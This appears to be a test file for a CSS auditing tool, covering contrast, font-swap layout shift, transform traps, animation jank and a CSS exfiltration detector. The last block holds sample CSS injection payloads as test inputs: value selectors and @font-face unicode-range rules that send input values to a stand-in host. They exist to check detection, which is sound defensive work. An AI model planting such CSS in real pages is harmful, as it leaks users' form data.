import { describe, expect, test } from "bun:test"
import { join } from "node:path"
import { readProjectStyles } from "../src/extract/css/project-styles"
import { verifyCssExfilSurface } from "../src/check/css-exfil/index"
import { runAutoExtractAudit } from "../src/verify/auto-extract-audit"
import { verifyJankDeep } from "../src/verify/deep/jank/index"
import { verifySystemsDeep } from "../src/verify/deep/systems/index"

const audit = async (rule: string, files: Readonly<Record<string, string>>) =>
  runAutoExtractAudit({ project: { rootDir: "/css-construct-fixture", files: Object.keys(files), readFile: (path) => files[path] }, enabledRuleIds: new Set([rule]) })

/** The compiled Tailwind rules for the classes of one component. */
const tailwind = async (source: string): Promise<string> => {
  const files: Readonly<Record<string, string>> = { "app.css": '@import "tailwindcss";', "app.tsx": source }
  const styles = await readProjectStyles({ rootDir: join(import.meta.dir, ".."), readFile: (path) => files[path] }, Object.keys(files))
  return styles.files.map((sheet) => sheet.source).join("\n")
}

describe("contrast constructs", () => {
  const rule = "a11y/contrast"
  const paint = (color: string, background = "white", before = "") => audit(rule, { "a.css": `${before}.a{color:${color};background:${background}}` })

  test("converts wide and device-independent colors", async () => {
    const pairs = [
      ["lab(30% 5 5)", "lab(80% 5 5)"],
      ["lch(30% 10 20)", "lch(80% 10 20)"],
      ["color(display-p3 0.2 0.2 0.2)", "color(display-p3 1 1 1)"],
      ["color(srgb-linear 0.02 0.02 0.02)", "color(srgb-linear 0.6 0.6 0.6)"],
      ["color-mix(in lab, black 80%, white)", "color-mix(in lab, black 20%, white)"],
    ] as const
    for (const [dark, pale] of pairs) {
      const safe = await paint(dark)
      expect(safe.findings).toEqual([])
      expect(safe.proved).toEqual([expect.objectContaining({ ruleId: rule, level: "interval-proved" })])
      const broken = await paint(pale)
      expect(broken.proved).toEqual([])
      expect(broken.findings).toEqual([expect.objectContaining({ code: rule, severity: "error", level: "interval-proved", location: "a.css:1 (.a)" })])
    }
  })

  test("does not decide gamut mapping or a changed transfer function", async () => {
    for (const [color, reason] of [
      ["lch(50% 130 150)", "requires gamut mapping"],
      ["color(display-p3 0 1 0)", "requires gamut mapping"],
      ["color(rec2020 0.2 0.2 0.2)", "differs between browser versions"],
    ] as const) {
      const result = await paint(color)
      expect(result.proved).toEqual([])
      expect(result.findings).toEqual([expect.objectContaining({ severity: "inconclusive", level: "unverified", message: expect.stringContaining(reason) })])
    }
  })

  test("substitutes the text color in a mixed background", async () => {
    expect((await paint("#111", "color-mix(in srgb, currentcolor 5%, white)")).proved).toHaveLength(1)
    const broken = await paint("#777", "color-mix(in srgb, currentcolor 60%, white)")
    expect(broken.proved).toEqual([])
    expect(broken.findings).toEqual([expect.objectContaining({ severity: "error", location: "a.css:1 (.a)" })])
  })

  test("gives each color scheme its own verdict", async () => {
    const both = ":root{color-scheme:light dark}"
    const safe = await paint("light-dark(#111, #eee)", "light-dark(white, black)", both)
    expect(safe.findings).toEqual([])
    expect(safe.proved.map(({ subject }) => subject)).toEqual([`${rule} (light color scheme)`, `${rule} (dark color scheme)`])
    const broken = await paint("light-dark(#111, #444)", "light-dark(white, black)", both)
    expect(broken.proved.map(({ subject }) => subject)).toEqual([`${rule} (light color scheme)`])
    expect(broken.findings).toEqual([expect.objectContaining({ severity: "error", message: expect.stringContaining("applies to the dark color scheme") })])
    // A fixed scheme ignores the preference of the user.
    expect((await paint("light-dark(#111, #444)", "light-dark(white, black)", ":root{color-scheme:light}")).findings).toEqual([])
    const open = await paint("light-dark(#111, #444)", "light-dark(white, black)")
    expect(open.proved).toEqual([])
    expect(open.findings).toEqual([expect.objectContaining({ severity: "inconclusive", message: expect.stringContaining("color-scheme") })])
  })
})

describe("web font swap", () => {
  const rule = "performance/cls-zero"
  const page = (face: string, text: string) =>
    audit(rule, {
      "i.html": `<!doctype html><html><head><style>body{margin:0}h1,p{margin:0;${text}}@font-face{font-family:"Web";src:url(w.woff2);${face}}</style></head><body><h1 id="h">Hi</h1><p id="p">text</p></body></html>`,
    })

  test("proves a fixed line box and reports an unknown metric change", async () => {
    const safe = await page("font-display:swap", "font:16px/20px Web,Arial;height:20px;white-space:nowrap")
    expect(safe.findings).toEqual([])
    expect(safe.proved).toEqual([expect.objectContaining({ ruleId: rule, level: "interval-proved", file: "i.html" })])
    const open = await page("font-display:swap;size-adjust:90%", "font:16px Web,Arial")
    expect(open.proved).toEqual([])
    expect(open.findings).toEqual([
      expect.objectContaining({ severity: "inconclusive", level: "unverified", message: expect.stringContaining("font-display: swap; size-adjust: 90%") }),
    ])
    expect((await page("font-display:optional", "font:16px Web,Arial")).findings).toEqual([])
  })
})

describe("deep CSS cascade", () => {
  const fixed = ".fix{position:fixed;top:0;left:0;width:10px;height:10px}"
  const source = 'export const App = () => (<main><div className="shell"><div className="fix">Menu</div></div></main>)'
  const verify = (css: string, tsx = source) => verifySystemsDeep({ source: tsx, fileName: "app.tsx", css: css + fixed })
  const trap = "css-fixed-trapped-in-transform"

  test("finds every property that contains a fixed child", async () => {
    for (const declaration of [
      "translate:1px",
      "rotate:1deg",
      "scale:1.1",
      "backdrop-filter:blur(1px)",
      "-webkit-backdrop-filter:blur(1px)",
      "perspective:1px",
      "content-visibility:auto",
      "transform-style:preserve-3d",
    ]) {
      const report = await verify(`.shell{${declaration}}`)
      expect(report.findings.map(({ code }) => code)).toEqual([trap])
      expect(report.proved).not.toContain("symbolic-css")
    }
    for (const declaration of ["translate:none", "perspective:none", "backdrop-filter:none", "content-visibility:visible", "transform-style:flat"]) {
      const report = await verify(`.shell{${declaration}}`)
      expect(report.findings).toEqual([])
      expect(report.proved).toContain("symbolic-css")
    }
  })

  test("does not decide a size container", async () => {
    const report = await verify(".shell{container-type:size}")
    expect(report.findings).toEqual([])
    expect(report.proved).not.toContain("symbolic-css")
    expect(report.incomplete.some(({ message }) => message.includes("container-type: size"))).toBe(true)
  })

  test("orders layers and the specificity of selector functions", async () => {
    const trapped = [
      "@layer a,b;@layer b{.shell{translate:1px}}@layer a{.shell{translate:none}}",
      "@layer a{.shell{translate:1px!important}}.shell{translate:none!important}",
      ":is(#x,main) .shell{translate:1px}main .shell{translate:none}",
      ".shell{translate:1px}:where(main .shell){translate:none}",
      ".shell:has(.fix){translate:1px}",
      "main{.shell{translate:1px}}",
    ]
    const clear = [
      "@layer a,b;@layer b{.shell{translate:none}}@layer a{.shell{translate:1px}}",
      "@layer a{main .shell{translate:1px}}.shell{translate:none}",
      ":is(#x,main) .shell{translate:none}main .shell{translate:1px}",
      ":where(main .shell){translate:1px}.shell{translate:none}",
      ".shell:has(.other){translate:1px}",
      "main{.other{translate:1px}}.shell{color:red}",
    ]
    for (const css of trapped) expect((await verify(css)).findings.map(({ code }) => code)).toEqual([trap])
    for (const css of clear) {
      const report = await verify(css)
      expect(report.findings).toEqual([])
      expect(report.proved).toContain("symbolic-css")
    }
    const open = await verify(
      ".shell:has(.other){translate:1px}",
      'export const App = ({ children }) => (<main><div className="shell">{children}<div className="fix">Menu</div></div></main>)'
    )
    expect(open.proved).not.toContain("symbolic-css")
  })
})

describe("deep CSS with compiled Tailwind", () => {
  const verify = async (body: string) => {
    const source = `export const App = () => (${body})`
    return verifySystemsDeep({ source, fileName: "app.tsx", css: await tailwind(source) })
  }
  const fixed = '<div className="fixed top-0">Menu</div>'

  test("uses the generated rules of the project", async () => {
    for (const name of ["translate-y-2", "transform translate-y-2", "backdrop-blur-sm", "md:translate-y-2", "-rotate-3"]) {
      const report = await verify(`<div className="${name}">${fixed}</div>`)
      expect(report.findings.map(({ code }) => code)).toEqual(["css-fixed-trapped-in-transform"])
      expect(report.incomplete).toEqual([])
    }
    // Tailwind 4 gives `transform` no value without another transform class.
    for (const name of ["transform", "p-4", "bg-black/50"]) {
      const report = await verify(`<div className="${name}">${fixed}</div>`)
      expect(report.findings).toEqual([])
      expect(report.proved).toContain("symbolic-css")
    }
  })

  test("keeps a state variant and an undefined class open", async () => {
    for (const [name, reason] of [
      ["hover:translate-y-2", "dynamic"],
      ["mystery", "No supplied stylesheet defines these classes: mystery."],
    ] as const) {
      const report = await verify(`<div className="${name}">${fixed}</div>`)
      expect(report.findings).toEqual([])
      expect(report.proved).not.toContain("symbolic-css")
      expect(report.incomplete.some(({ message }) => message.includes(reason))).toBe(true)
    }
  })
})

describe("deep animation CSS", () => {
  const found = async (css: string) => {
    const report = await verifyJankDeep(css, "a.css", {})
    return { codes: report.findings.map(({ code, line }) => `${code}:${line}`), open: report.incomplete.length > 0 }
  }

  test("reads transition lists, calc() times, layers and nested rules", async () => {
    const layout = "layout-triggering-animation:2"
    for (const css of [
      ".a{\ntransition:opacity 1s,width .2s ease 1s}",
      ".a{\ntransition:max-height calc(1s * 2)}",
      ".a{.b{\ntransition:inset 1s}}",
      "@layer a,b;@layer b{.a{\ntransition:width 1s}}@layer a{.a{transition:none}}",
    ])
      expect(await found(css)).toEqual({ codes: [layout], open: false })
    for (const css of [
      ".a{transition:width calc(1s - 1s)}",
      ".a{transition:translate 1s,rotate 1s,scale 1s}",
      ".a{content:'transition: width 1s'}",
      ".a{transition:opacity 1s;@starting-style{opacity:0}}",
      "@layer a,b;@layer b{.a{transition:none}}@layer a{.a{transition:width 1s}}",
    ])
      expect(await found(css)).toEqual({ codes: [], open: false })
    expect(await found(".a{\ntransition:1s}")).toEqual({ codes: ["transition-all:2"], open: false })
  })

  test("keeps an undeclared time or an unresolved import open", async () => {
    for (const css of [".a{transition:width var(--t)}", '@import "x.css";.a{transition:opacity 1s}']) expect(await found(css)).toEqual({ codes: [], open: true })
  })
})

describe("CSS exfiltration positions", () => {
  const verify = (css: string) => verifyCssExfilSurface(css, { hasUntrustedCss: true })

  test("finds value selectors and requests in every position", () => {
    for (const css of [
      ".f{& input[value^=a]{background:url(//e.test/a)}}",
      "[*|value^=a]{color:red}",
      ".a{background:image-set('https://e.test/a' 1x)}",
      "@import'https://e.test/a.css';",
      "@font-face{font-family:x;src:url(https://e.test/a);unicode-range:U+61}",
    ]) {
      const report = verify(css)
      expect(report.ok).toBe(false)
      expect(report.findings.some(({ severity }) => severity === "error")).toBe(true)
      expect(report.sanitizedCss).not.toContain("e.test")
    }
  })

  test("accepts text that is not a request", () => {
    for (const css of [".a{color:red}", ".a{content:'url(https://e.test/a)'}", ".a{.b{color:red}}"])
      expect(verify(css)).toMatchObject({ ok: true, findings: [], sanitizedCss: css })
  })

  test("reports a request address that the source does not fix", () => {
    const report = verify(".a{background:image-set(var(--u) 1x)}")
    expect(report).toMatchObject({ ok: false, proofLevel: "unverified" })
    expect(report.findings).toEqual([expect.objectContaining({ code: "unresolved-css", severity: "inconclusive" })])
  })
})
